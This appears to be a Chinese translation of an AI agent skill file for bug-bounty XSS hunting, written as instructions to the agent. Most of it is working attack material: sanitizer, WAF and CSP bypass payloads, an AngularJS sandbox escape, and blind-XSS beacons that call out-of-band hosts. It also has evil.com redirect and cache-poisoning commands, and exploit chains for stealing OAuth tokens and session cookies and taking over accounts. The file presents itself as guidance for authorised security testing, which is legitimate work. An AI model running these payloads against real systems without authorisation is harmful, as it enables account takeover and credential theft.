---
name: hunt-xss
description: Hunting skill for xss vulnerabilities. Built from 29 cited public bug bounty reports. Use when hunting xss on any target. For markup injection that reflects raw HTML but does NOT execute JavaScript (no `<script>`/event-handler execution), see hunt-html-injection — escalate here once script execution is possible.
sources: github, hackerone_public
report_count: 29
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-xss/SKILL.md](../../../../skills/hunt-xss/SKILL.md)

## 自主测试优先级

**在声称 XSS 之前先验证反射：编码决定一切。**

你的 payload 必须以尖括号未转义的形式出现在响应体中。`<script>` 就是 XSS。`&lt;script&gt;` 是安全编码，不可判定为存在漏洞。

**在你的证明 payload 中使用唯一的数字 canary**：例如 `<script>alert(91234)</script>` 或 `"><img src=x onerror=alert(91234)>`。选择一个有辨识度的 4 位以上数字，而不是 `alert(1)`。练习页面的提示文本中满是*示例* payload，如 `alert(1)`/`alert('XSS')`；唯一数字是你区分自己的反射 payload 与页面诱饵示例的方式。证明标准 = 你的 `alert(<canary>)` 以原始、未转义的尖括号出现在响应中。

**按顺序尝试以下上下文：**

1. **内联脚本注入**（HTML 上下文允许新标签时有效）：

   ```
   <script>alert(CANARY)</script>
   ```

   使用你的证明约定指定的任意 canary 字符串。当 `<script>alert(CANARY)` 原样出现（而非 HTML 编码）在响应中时即确认。

2. **属性事件注入**（当 `<` 被过滤但属性可注入时）：

   ```
   " onmouseover="alert(CANARY)
   " onerror="alert(CANARY)
   " onload="alert(CANARY)
   ```

3. **URL/href 上下文：**
   ```
   javascript:alert(CANARY)
   ```

**区分成功与失败：**

- **存在漏洞：** 响应包含未转义的 `<script>alert(`，浏览器会执行它
- **被过滤/安全：** 响应包含 `&lt;script&gt;` 或 `&#x3C;script&#x3E;`，已正确编码
- **被阻止：** 响应为错误，或反射值完全不存在

**对于存储型 XSS：** 注入到其他页面会显示的字段（评论、用户名、工单标题）。然后获取渲染页面并检查未转义的 payload。任何用户查看该页面时 payload 就会执行：比反射型严重性更高。

---

## 高价值目标

当 XSS 同时结合**高权限上下文 + 持久化投递 + 范围升级**时价值很高。最高赏金来自：

- **管理面板和已认证仪表盘**（例如 `*/admin`、`*/settings`）：攻击者可以劫持高权限会话、窃取令牌或转向账户接管
- **支付/金融流程**（`paypal.com`、结账页、货币换算器）：此处的 XSS 支持大规模凭据收集和金融欺诈
- **协作功能中的存储型 XSS**（wiki、Markdown 渲染器、问题跟踪器、RDoc、标签、标记）：一个 payload 感染每个查看者，成倍放大影响
- **SSO/登录页**（例如 `paypal.com/signin`）：此处的 XSS 极为严重，因为它可窃取整个平台的认证令牌
- **共享 SaaS 租户表面**（`*.myshopify.com`、`api.collabs.*`）：一个租户上下文中的 XSS 可能渗透跨租户边界
- **帮助/文档站点**（`help.shopify.com`）：单独看严重性较低，但通常清理更宽松，且用户信任度高
- **SVG/文件上传端点**：经常同时绕过 CSP 和清理

**回报最高的资产类型：** 主产品域名 > 管理子域名 > API 端点 > 营销/帮助站点

---

## OOB-Or-It-Didn't-Happen Gate（盲打/存储型 XSS）

对于盲打和存储型 XSS：声称需要带外确认，与盲打 SSRF 相同。当 payload 真的在某处浏览器中执行时（管理员查看日志、SOC 分析师打开工单、邮件渲染存储的 payload），OOB 接收器才会触发。

### 什么不算确认

- ASP.NET 请求验证器拒绝了你的 `<` 并返回不同状态码 → 不是 XSS，只是 WAF 噪声。
- 你的 payload 以 URL 编码或 HTML 编码出现在响应体中 → 不是 XSS，这是正确的输出编码。
- 表单 action 属性以 `%22onclick%3D…` 包含你的 payload 字符串 → 不是 XSS，浏览器不会解码 HTML 属性值内的 URL 编码；`%22` 在 DOM 中保持为字面 `%22`。
- 你的 `<script>` 标签在响应中显示为 `&lt;script&gt;` → 不是 XSS，这是转义。

### 什么才算确认

- payload 被存储/反射/排队后，发往你唯一 Collaborator 子域名的请求（例如 `bxss-err-<random>.<collab>.oastify.com`）到达 OOB 监听器。
- 对于存储型 XSS：请求会在**数小时或数天后**管理员查看受影响资源时到达。在评估项目早期植入 payload，并保持监听器开启。
- 触发请求的 User-Agent 是浏览器（Mozilla/Chrome），而非服务器自己的后端 HTTP 客户端。

### 在哪里植入盲打 XSS 信标

任何其值之后可能在管理 UI / 日志查看器 / 邮件 / 报告中查看的字段：

- 错误消息（`?ErrorMessage=<svg onload=fetch('//bxss-<tag>.<collab>/x')>`）
- 认证流来源参数（`?Source=`、`?ReturnUrl=`）
- 登录表单用户名字段（管理员可能查看失败登录的审计日志）
- User-Agent 头（部分 SOC 控制台将 UA 渲染为 HTML）
- Referer 头（部分分析仪表盘将 Referer 渲染为 HTML）
- 注册/联系表单上的邮箱地址
- 文件上传文件名

**始终按接收点（sink）为 Collaborator 子域名打子标签**，以便回调识别哪个字段触发。

**来自一次授权评估项目的经验：** 在 `ErrorMessage`、`Source`、Authentication.asmx 用户名字段、User-Agent 头、Referer 头和请求路径中植入了 10 个盲打 XSS Collaborator 信标。在 10 分钟轮询窗口内零回调。结论：SharePoint SOC 在不会渲染 HTML 的工具中查看日志/错误，并且 ASP.NET 请求验证器会在 payload 到达存储前阻止查询字符串中的 `<`。存储型 XSS 声称被正确撤回。

### 盲打 XSS 技巧：先侦察，再执行

将 _“是否触发/在哪里触发”_ 与 _“JS 是否运行”_ 解耦。首先发送裸图像信标，读取回传内容，然后再附加执行 payload。

1. **把回连当作侦察步骤，而非 payload。** 首先仅注入 `<img src=//OOB>`（协议相对）。在你尝试运行 JS 之前会先得到两个信号：(a) 注入点是否渲染你的标记；(b) 请求的 `Referer` 加上任何 CSP 报告告诉你*它在哪里*触发。确认注入点、收集上下文，*然后*再升级到执行。

2. **使用 `referrerpolicy="unsafe-url"` 泄露触发页面 URL。** 在内部仪表盘上，`onerror=` JS 常被 CSP 阻止，但图片仍会加载。在你*自己*的标签上设置 `<img src=//OOB referrerpolicy="unsafe-url">`：回连随后会在 `Referer` 中携带完整内部 URL，足以证明“它在内部管理面板上触发”，即使脚本被阻止也能获得研判。（本仓库通常只将 `Referrer-Policy` 视为缺失加固头的关注点；在你自己的 payload 上攻击性地设置它则是反向利用。）

3. **悬空/未闭合标签击败服务端过滤器。** 朴素清理器会在*完整*、已识别的标签（`<img ...>`、闭合元素）上触发，却漏掉未终止的标签。`<svg/onload=import('//OOB') x=` 保持未闭合会把其后所有内容吸入 `x=` 属性；过滤器从未看到完整标签，浏览器仍会解析并触发。它与 mXSS 和 svg+style 是不同原语：只要*闭合*标签被过滤而开放标签可能不被过滤时，就尝试它。

4. **当 `onerror` 被阻止时泄露 CSP 本身。** 你已确认注入（图片回连），但脚本被 CSP 阻止，需要策略来选择绕过方式。诱导页面交出合并后的策略：在信标响应中返回 `Content-Security-Policy-Report-Only` / `Link` 头，触发 CSP 报告 POST 到你的 `report-uri` / `report-to` 端点。SVG 在这方面有干净的利用原语（它构建自己的 XML DOM）。报告体会携带策略（多个策略合并为最严格并集）：现在你知道了 `script-src` 和允许列表来源，可以选择落地载体。本仓库通常只覆盖 CSP _绕过_，从不涉及泄露策略；这是缺失的侦察另一半。

5. **CSP 友好回调 + 超大 payload。** 用协议相对 `//OOB` 和裸 `https:OOB` 规避 scheme 过滤。在一个 payload 中堆叠多个 OOB 接收点（`img-src`、`font-src`、`style`、`link`），让*某个东西*在不违反策略允许范围的情况下触发。在字符限制下，将一个 payload 拆分到两个注入点/页面。

   - **范围注意事项：** 通过注册一个*看起来*在允许列表中的域名（`googleapis`/`script.google.com` 的仿冒域）使回调落入目标 CSP 内，属于近似域名抢注：仅在你有合法控制的资产或项目明确允许时才行；否则使用范围内的 OOB 主机。

> 来源：公开的盲打 XSS 技巧（会议/播客对真实漏洞赏金直播活动发现项的讨论），已在你自己的目标上复现。在报告中引用该技术，而非这些笔记：你实际的 PoC 才是证据。

---

## 攻击面信号

**URL 模式：**

```
/admin*
/settings*
/wiki*
/reports*
?utm_source=
?redirect=
?q=
?search=
?callback=
?return_url=
/render*
/preview*
/documentation*
```

**响应头（弱防御信号）：**

```
Content-Type: text/html (without nosniff)
Content-Security-Policy: (absent or using unsafe-inline)
Content-Type: image/svg+xml (CSP often not applied)
X-XSS-Protection: 0
```

**源代码中提示 DOM XSS 的 JS 模式：**

```javascript
document.write(
innerHTML =
location.hash
location.search
location.href
document.referrer
eval(
setTimeout(string,
setInterval(string,
$.html(
$(location
```

**技术栈信号：**

- 使用 `html_safe`、`raw`、`translate`、Action Text 或 ActionView sanitize 辅助方法的 Rails 应用
- GitLab/GitHub Markdown 管道（Banzai、Kramdown、RDoc、Kroki）
- 允许 SVG 上传或渲染的应用
- 在允许列表中使用 `style` 标签的站点
- Kroki/Mermaid/PlantUML 图表渲染端点
- 已认证页面之前的缓存层（缓存投毒向量）

---

## 分步漏洞挖掘方法论

1. **梳理所有反射点**：爬取目标并识别用户输入出现在 HTML 输出中的每一处。优先关注：URL 参数、表单字段、HTTP 头（User-Agent、Referer）、文件上传名称/内容，以及渲染在 UI 中的 API 响应字段。

2. **按类型分类**：判断每个反射是反射型（URL 参数 → 响应）、存储型（数据库 → 后续渲染）还是基于 DOM 的（JS 读取 URL/storage → DOM 接收点）。每种类型需要不同的 payload 投递方式。

3. **探测清理器行为**：先发送无害 canary 字符串 `aaa"bbb'ccc<ddd`，判断哪些字符被转义。观察输出处于 HTML 上下文、属性上下文、JS 上下文还是 URL 上下文。

   **标记规范：** 选择 canary 字符串时，必须是唯一随机字母数字串（8+ 字符，不含英文单词或协议关键字）。坏标记：`test`、`marker`、`evil`、`attacker`、`payload`、`javascript`、`script`。好标记：`cpmark987abc`、`x4hd2k9pq`、`__ZZ_MARKER_<random>_ZZ__`。在声称存在反射之前，在基线（无标记）响应中搜索该标记：如果它自然出现在页面中（例如 `javascript` 一词出现在每个页面的帮助链接 href 里），那就是误报陷阱，需要换一个标记。这一项检查就能拦截 80% 的误报反射报告。

4. **测试允许列表标签组合**：若使用了清理器，探测危险标签组合：`<math>+<style>`、`<svg>+<style>`、`<iframe srcdoc>`、带表达式的 `<style>`。

5. **挖掘 SVG 和文件上传向量**：上传包含 `<script>` 标签的 SVG 文件。检查 Content-Type 响应头。分别测试 CSP 是否适用于 SVG 响应。

6. **测试 Markdown/文档渲染器**：在 wiki、README 或文档字段中尝试：`[text](javascript:alert(1))`、内联 HTML 注入、Kroki/Mermaid payload、RDoc `link:javascript:` 语法。

7. **检查重定向参数**：测试 `?redirect=javascript:alert(1)` 和 `?return_url=//evil.com`：寻找因重定向清理不当导致的单击 XSS。

8. **探测 UTM 和分析参数**：`utm_source`、`utm_medium`、`utm_campaign` 在营销页面上经常未经清理就反射。

9. **测试 CSP 绕过机会**：若存在 CSP，寻找：允许域上的 JSONP 端点、style-src 中的 `unsafe-inline`、绕过 script-src 的 SVG、白名单 CDN 上的脚本 gadget。

10. **尝试在资料/元数据字段中实施存储型 XSS**：用户名、简介、标签名、标签颜色、组织名：这些字段在多种上下文中渲染，验证通常更弱。

11. **检查缓存投毒**：测试反射型 XSS payload 能否被缓存并提供给其他用户（尤其是在 CDN 前置的页面上），将反射型 XSS 转化为存储型等效。

12. **在目标浏览器中验证**：报告前始终在真实浏览器中确认。许多 payload 在 Burp 中回显，但因 CSP、输出编码、框架自动转义、上下文不匹配、WAF 规范化或浏览器 HTML 解析差异而无法在真实浏览器中执行。（注意：Chrome 的 XSS Auditor 已在 Chrome 78 / 2019 年 10 月移除，当前没有浏览器还内置它：永远不要把失败的 PoC 归咎于“XSS auditor”。）

---

## payload 与检测模式

**基础上下文探测：**

```html
aaa"bbb'ccc<ddd>eee`fff
```

**反射型 XSS：URL 参数基线：**

```
?q=<script>alert(document.domain)</script>
?q="><script>alert(1)</script>
?utm_source=<svg onload=alert(1)>
?redirect=javascript:alert(document.domain)
```

**属性上下文逃逸：**

```html
" onmouseover="alert(1)
' onmouseover='alert(1)
`onmouseover=alert(1)
```

**基于 SVG（CSP 绕过）：**

```html
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.domain)</script>
</svg>
```

**清理器绕过：math+style 组合：**

```html
<math><style><img src=x onerror=alert(1)></style></math>
```

**清理器绕过：svg+style 组合：**

```html
<svg><style><img src=x onerror=alert(1)></style></svg>
```

**Markdown/RDoc javascript: 链接：**

```markdown
[Click me](javascript:alert(document.domain))
```

**Kroki/图表注入：**

```
```kroki
plantuml
@startuml
:<script>alert(1)</script>;
@enduml
```

```

**DOM XSS via hash/search:**
```javascript
// In browser console to test sink
location.hash = '#"><img src=x onerror=alert(1)>'
location.href = 'https://target.com/page#<script>alert(1)</script>'
```

**源代码审计的 Grep 模式：**

```bash
# Find dangerous sinks in JS
grep -rn "innerHTML\|document\.write\|eval(\|setTimeout(\|location\.hash\|location\.search" --include="*.js"

# Find unsafe Rails helpers
grep -rn "html_safe\|raw(\|sanitize\|translate" --include="*.erb" --include="*.rb"

# Find reflected params in responses
grep -i "utm_source\|utm_medium\|redirect\|return_url\|callback\|next" --include="*.html" -r
```

**检测反射的 Curl 命令：**

```bash
curl -sk "https://target.com/search?q=XSSCANARY" | grep -i "XSSCANARY"
curl -sk "https://target.com/page?utm_source=XSSCANARY" | grep -i "XSSCANARY"
```

**缓存投毒测试：**

```bash
# Send payload then fetch with clean session to see if cached
curl -sk "https://target.com/page?param=<script>alert(1)</script>" -H "X-Forwarded-Host: evil.com"
curl -sk "https://target.com/page" | grep -i "evil.com"
```

---

## 常见根本原因

1. **在 Rails 中信任 `html_safe`**：开发者在部分清理后将字符串标记为安全，或在用户提供的数据上链式调用 `.html_safe` 而未经完整清理。

2. **允许列表清理器包含危险标签组合**：同时允许 `style` 与 `math` 或 `svg` 会创造 mXSS（变异 XSS）机会，即使单个标签看似无害。

3. **第三方渲染管道**：当图表/渲染引擎未沙箱化且输出未重新清理时，Markdown 转 HTML 管道（Banzai、Kramdown、Kroki）引入 XSS。

4. **未经编码反射 URL 参数**：UTM 参数、重定向 URL 和搜索词未经适当 HTML 编码就反射进页面 HTML 或 JS，尤其是在被视为低安全性的营销/帮助页面上。

5. **将 SVG 当作非脚本内容**：开发者对 HTML 响应应用 CSP，却忘记 `image/svg+xml` 响应可以执行 JavaScript，且通常不受同一 CSP 头覆盖。

6. **不完整的清理器补丁**：经 CVE 修补的清理器会被细微变体绕过（例如 CVE-2022-32209 的不完整修复表明清理器逻辑很难做对，从而产生绕过链）。

7. **`javascript:` scheme 未在 href/src 中阻止**：链接渲染器（RDoc、Markdown）未能阻止 href 属性中的 `javascript:` URL，将其视为有效外链。

8. **缓存层存储已认证用户输入**：CDN 或反向代理缓存存储包含用户可控 XSS payload 的响应，并将其提供给后续未认证用户。

9. **文件上传未强制 Content-Type**：接受 SVG 或 HTML 文件并直接提供，而不强制 `Content-Disposition: attachment` 或覆盖 Content-Type。

10. **翻译辅助方法 XSS**：Rails `translate`/`t()` 辅助方法将翻译字符串标记为 HTML 安全并插值用户输入，从而可通过 locale 键注入。

---

## 绕过技术

**CSP 绕过：**

- SVG 上传绕过 script-src，因为 `image/svg+xml` 响应可能不继承页面的 CSP
- 在白名单域上寻找 JSONP 端点（`*.googleapis.com`、`*.cloudflare.com`）
- 使用 `<base>` 标签注入重定向脚本来源
- 利用 style-src 中的 `unsafe-eval` 或 `unsafe-inline` 执行基于 CSS 的攻击
- 使用 `<link rel=preload>` 或 `<meta http-equiv>` gadget 绕过严格策略

**清理器绕过：**

- **mXSS（变异 XSS）：** 注入在被清理器解析时安全、但被浏览器重新解析时发生变异的 HTML（例如 `<math><style><img onerror=...>`）
- **标签组合攻击：** `<svg>` + `<style>` 或 `<math>` + `<style>` 制造解析歧义
- **属性引号变体：** `onmouseover=alert(1)` 不带引号、反引号分隔符
- **HTML 实体编码：** href 值中的 `&#106;avascript:` 或 `&#x6A;avascript:`
- **协议变体：** `javascript:`、`vbscript:`、`data:text/html`

**过滤器规避：**

```html
<!-- Case variation -->
<ScRiPt>alert(1)</ScRiPt>
<!-- Null bytes (legacy/weak — null bytes rarely survive modern HTTP/HTML parsing; low success, don't rely on it) -->
<scr\x00ipt>alert(1)</scr\x00ipt>
<!-- Tag breaking -->
<svg/onload=alert(1)>
<!-- Event handler alternatives -->
<body onpageshow=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>
```

**WAF 绕过：**

```javascript
// Obfuscated payloads
<svg onload=eval(atob('YWxlcnQoMSk='))>
// String splitting
<script>ale\u0072t(1)</script>
// HTML5 event handlers that WAFs miss
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
```

**基于重定向的 XSS 绕过：**

```
?next=javascript://%0aalert(1)
?next=javascript&colon;alert(1)
?redirect=//evil.com/%0d%0a%0d%0a<script>alert(1)</script>
```

**AngularJS 客户端模板注入（CSTI）与沙箱逃逸：**

- _检测：_ 页面使用 AngularJS（寻找 `ng-app`/`ng-controller` 属性、`angular.js`/`angular.min.js` 或 `{{ }}` 插值）。用 `{{7*7}}` 探测反射参数：若渲染为 `49`（而非字面文本），则该值被作为 Angular 表达式求值。始终驱动 `browser` 工具，使表达式实际求值。
- _通过逃逸沙箱执行 JS_（技术取决于 AngularJS 版本）：
  - 常见：`{{constructor.constructor('alert(1)')()}}` 或 `{{$eval.constructor('alert(1)')()}}`。
  - **困难变体：`$eval` 不可用且字符串字面量被禁止：** 覆盖 `String.prototype.charAt`（这会禁用沙箱的逐字符字符串检查），然后使用 `orderBy` 过滤器和 `String.fromCharCode` 以完全不用引号的方式构建 JS。Payload 结构（自行填入占位符）：
    ```
    ?PARAM=1&toString().constructor.prototype.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(CODES)=1
    ```
    - `PARAM` = 你找到的反射参数。
    - `CODES` = 你想运行的 JavaScript 的逗号分隔字符码，**自行计算**（例如将 `x=alert(1)` 的每个字符转换为字符码）。`toString()` 产生不带引号的字符串；`[].join` 替换 `charAt`；`orderBy` 调用过滤器；`fromCharCode(CODES)` 从字符码重建你的 payload。
- 仅适用于**旧版 AngularJS（<1.6）**；现代框架（Angular 2+、React、Vue）不受影响。

---

## Gate 0 验证

在撰写报告之前，回答全部三个问题：

1. **攻击者现在能做什么？**
   攻击者必须演示具体操作：在目标域上于受害者浏览器会话中执行 JavaScript、窃取会话 cookie/令牌、以受害者身份执行操作，或窃取敏感数据。“弹出警告框”不够：要说明警告框在访问权限上*代表*什么（例如“我可以读取 `document.cookie`，其中包含用于所有管理 API 调用的认证令牌”）。

2. **受害者损失了什么？**
   受害者必须失去真实的东西：会话控制（账户接管）、敏感数据（cookie、CSRF 令牌、PII）、金钱（未经同意执行金融操作）或信任（通过 DOM 操纵进行凭据钓鱼）。如果受害者是公开页面上无会话的未认证用户，量化*该*用户浏览器暴露了什么。

3. **能否从零开始在 10 分钟内复现？**
   你必须有一个自包含的 PoC URL 或步骤序列，任何审核者无需预先设置即可跟随。payload 必须在当前浏览器（最新 Chrome/Firefox）中无需特殊配置即可触发。如果只在过时浏览器中有效或要求受害者安装特定扩展，很可能不被接受。

---

## 真实影响示例

**场景 1：通过登录页缓存投毒的存储型 XSS**
攻击者发现某大型支付平台的登录页会反射用户可控输入，并被 CDN 层缓存。通过发送精心构造的请求污染缓存，攻击者将反射型 XSS 转化为存储型等效，对访问登录页的每个用户触发。影响：大规模凭据收集：每个访问登录页的用户凭据都会被捕获。被绕过的 CSP 使修复需要同时进行代码修复和缓存清理。

**场景 2：通过 Wiki 中图表渲染的存储型 XSS**
某开发者平台的 wiki 功能集成了第三方图表渲染服务（Kroki）。攻击者构造恶意图表 payload，在渲染时以查看该 wiki 页面的任意用户为上下文执行任意 JavaScript。由于 wiki 在团队成员包括项目所有者和管理员之间共享，payload 可以静默窃取 OAuth 令牌并以每个查看者的名义执行管理操作，实际上通过单个存储型 payload 达成组织级账户接管。

**场景 3：通过标签颜色字段的清理器绕过及 CSP 绕过**
某项目管理平台修补了标签颜色字段中的 XSS 漏洞，但修复不完整。研究人员发现，将 `style` 标签允许列表与特定标签嵌套（`svg>style`）组合，会使清理器的输出在被浏览器解析时发生变异，从而执行注入的 JavaScript。该 payload 还绕过了平台的 Content Security Policy，因为注入发生在允许列表内的内联 style 上下文中。影响：任何拥有标签创建权限的用户（通常是所有项目成员）都可以注入持久 XSS，对每个项目访客触发，从而在同一项目命名空间内实现跨用户会话窃取。

---

## 利用链与组合（高级挖掘）

在成熟项目上，XSS 作为单独发现项只能拿到 Low-Medium。真正的赏金集中在将 JS 执行转化为账户接管、大规模受害者影响、CSP 绕过或令牌窃取的链上。组合思维是：_“我的 XSS 一旦执行能解锁什么？”_ 而答案总是超越 `alert(1)` 的东西。

### 链 1：反射型 XSS + 缓存投毒 → CDN 规模的持久存储型 XSS（Kettle 类）

- **A.** 识别一个反射型 XSS：易受攻击的输入落入响应体，且响应可缓存（`Cache-Control: public, max-age=…`）。
- **B.** 识别一个影响缓存体的未键入（unkeyed）输入：通常是 `X-Forwarded-Host`、`X-Original-URL`、未键入的 cookie，或从缓存键中剥离但反射进响应体的参数。
- **C.** 通过未键入输入发送单个带 XSS payload 的请求。缓存存储被污染的响应。随后每个 CDN 边缘访客都会在整个 TTL 内收到它。
- **影响：** 自己制造的反射型 XSS 变成持久存储型 XSS，影响受影响地理区域内的每个访客，直到缓存过期。无需逐个受害者交互。
- **真实形态：** Glassdoor 通过缓存投毒的反射转存储型 XSS，H1 #1424094（2021-2022）；Kettle “Practical Web Cache Poisoning” 研究。交叉引用 `hunt-cache-poison` 已公开披露报告引用 #4。

### 链 2：Self-XSS + CSRF 触发 → 有效存储型 XSS → ATO

- **A.** 确认资料字段中的 self-XSS（`bio`、`display_name`、`signature`）：payload 仅在同一个已登录用户查看自己的资料时执行。
- **B.** 找到会修改该字段的 CSRF 易受攻击端点（无 anti-CSRF 令牌，或 `text/plain` enctype 绕过）。
- **C.** 构造攻击者托管的页面，提交将 `bio` 设为 XSS payload 的 CSRF 表单。受害者访问攻击者页面 → CSRF 触发 → 受害者资料被更新 → 受害者下次访问自己的资料时执行攻击者 JS。
- **影响：** “没有赏金”的 Self-XSS 变成 ATO。payload 在受害者的已认证会话中运行：提取 cookie、通过 XHR 强制改邮箱、密码重置 → 完全 ATO。
- **真实形态：** 2019-2023 年社交平台上的多起 H1 披露。交叉引用 `hunt-csrf` 第 7 步（针对资料修改的表单型 CSRF）。

### 链 3：/signin 或 /oauth 回调上的 DOM XSS → Fragment 令牌捕获 → ATO

- **A.** 在 `/signin`、`/oauth/callback` 或 `/auth/return` 页面上找到 DOM XSS：通常是将 `document.location.hash` 未经转义解析进 DOM。
- **B.** OAuth 隐式流回调经常将令牌落在 URL fragment（`#access_token=...`）中。fragment 不会发送给服务器；只有浏览器能看到。
- **C.** XSS payload 读取 `document.location.hash`，进行 base64 编码，并通过 `Image()` 外带到攻击者域名。攻击者现在持有 OAuth 访问令牌。
- **影响：** 跨平台 ATO。访问令牌通常授予对 Facebook/Google/Microsoft 用户数据的 API 范围；部分实现直接将该令牌用作会话。
- **真实形态：** Detectify “Dirty Dancing” 多厂商 OAuth 令牌泄露（F. Rosén，2022）；Zoom OAuth 链式 ATO $15,000（H1 / Harel Security，2024）。交叉引用 `hunt-oauth` 已公开披露报告引用 #19 和 #20。

### 链 4：SVG 上传 XSS + CSP 绕过 → 可信源上的 JS 执行 → Cookie/令牌窃取

- **A.** 识别接受 `image/svg+xml` 的文件上传功能。SVG 文件是 XML，可包含 `<script>` 标签：许多清理器处理 PNG/JPG，却原样放行 SVG。
- **B.** CSP 通常适用于 HTML 响应，但不适用于 `image/svg+xml` 响应。SVG 在提供它的任意源上下文中执行 JS。
- **C.** 如果 SVG 同源提供（当上传到 `target.com/uploads/<sha>.svg` 时很常见），执行的 JS 拥有完整会话 cookie 访问权限，并可调用任意同源 API。
- **影响：** 可信源上的存储型 XSS，且无需经过任何反射/存储内容向量：完全绕过 CSP；拉取会话 cookie、调用改密端点、ATO。
- **真实形态：** 多个已披露案例涉及 SaaS 上传器；交叉引用 `hunt-file-upload` SVG 章节以及 `hunt-xxe` 已公开披露报告引用 #3 和 #4（Zivver/Lab45 SVG 上传链）。

### 链 5：postMessage XSS + 源检查绕过 → 跨源令牌外带 → ATO

- **A.** 识别 `window.addEventListener('message', handler)`，其中 `handler` 不检查 `event.origin`（或用 `indexOf`/`endsWith` 检查，但在 `target.com.attacker.com` 上失效）。
- **B.** 攻击者页面在弹窗或 iframe 中打开 `target.com`。加载后发送 `postMessage` payload，被 handler eval、作为 XSS 处理，或用于提取 `document.cookie`。
- **C.** Handler 在 `target.com` 上下文中执行；响应被 `postMessage`'d 回传给攻击者页面，通过 `event.source.postMessage(stolenData, '*')`。
- **影响：** 跨源 JS 执行和外带且无 CSP 违规：`postMessage` 是合法的跨源通道；CSP 不限制它。令牌窃取/会话劫持。
- **真实形态：** Detectify “Dirty Dancing” 多厂商 postMessage gadget（2022）；Zoom OAuth + postMessage 链（2024）。交叉引用 `hunt-oauth` 已公开披露报告引用 #19、#20。

### 链 6：Markdown/Wiki XSS + 高权限查看者 → 跨权限存储型 XSS

- **A.** 协作内容字段中的存储型 XSS（wiki 页面、问题评论、客户工单、支持回复）：由于对 `<style>`、`<math>`、`<svg>` 或属性过滤器的允许列表不足，payload 在 Markdown 渲染后仍然存活。
- **B.** 该协作内容被高权限用户（管理员、拥有提升权限的支持坐席、项目维护者）查看。
- **C.** 高权限查看者的会话在其已认证上下文中执行 payload：向仅管理员端点发起 XHR、更改攻击者角色、从仅管理员面板窃取机密。
- **影响：** 通过存储型 XSS 从低权限用户提升为管理员：攻击者以高权限用户的名义提升自己。
- **真实形态：** GitLab/Jira/Confluence 的 Markdown XSS 到管理员权限提升类别；常见赏金模式为 High（在单独存储型 XSS 基础上升级权限严重性）。

### 操作者级模式

当你确认 A 处的 XSS 时，立即问：这段 JS 现在能访问什么状态变更端点或令牌存储？_payload 在哪里运行，谁会看到？_ 链的赏金是单独 XSS 赏金的 5-20 倍。提交前的纪律闸门：未演示终端影响（ATO/令牌外带/权限提升）时，不要把 XSS 提交为“Critical”；否则按 Medium 提交。

交叉引用：

- `hunt-cache-poison`：链 1
- `hunt-csrf`：链 2
- `hunt-oauth`：链 3、5
- `hunt-file-upload` / `hunt-xxe`：链 4
- `hunt-ato`：链 2、3、4、5 的终端影响

---

## 相关技能与链

- **`hunt-cache-poison`**：当易受攻击参数未键入时，反射型 XSS 在 CDN 规模上变成存储型等效。链原语：`X-Forwarded-Host: attacker.com` 污染缓存响应，其中的 `<script src=...>` 现在指向 attacker.com → 每个 CDN 边缘访客都会执行攻击者 JS，无需任何逐受害者交互。
- **`hunt-csrf`**：源上的 XSS 自动击败 SameSite=Lax 以及对状态变更端点的同源检查。链原语：资料 bio 中的存储型 XSS → fetch(`/settings/email`, {method:'POST', body:'email=attacker@evil'}) 携带受害者 cookie 和源执行 → 静默改邮箱 → 密码重置 → 完全 ATO，受害者甚至无需离开页面。
- **`hunt-http-smuggling`**：走私将 XSS payload 投递进下一个受害者请求的响应队列，即使端点会清理自己的输入。链原语：走私一个请求，其响应（携带攻击者 HTML）作为下一个合法用户 GET / 的响应体提供 → 对每个访客实现反射型 XSS，且其地址栏中看不到任何 URL 参数。
- **`security-arsenal`**：在手工构造 payload 之前，先用 XSS payload 库（SVG+style、math+style mXSS、CSP 绕过 JSONP gadget、WAF 遗漏的 HTML5 事件处理器）；还有 always-rejected 列表，用于确认 self-XSS/仅 alert 的 PoC 不可提交。
- **`triage-validation`**：在声称仅在攻击者自己会话中触发的存储型 XSS 为 Critical 之前，或在声称 canary 在响应体中以 HTML 编码（`&lt;`）出现的反射型 XSS 之前，运行 Pre-Severity Gate：这是两种最常见的降级为 N/A 的陷阱。
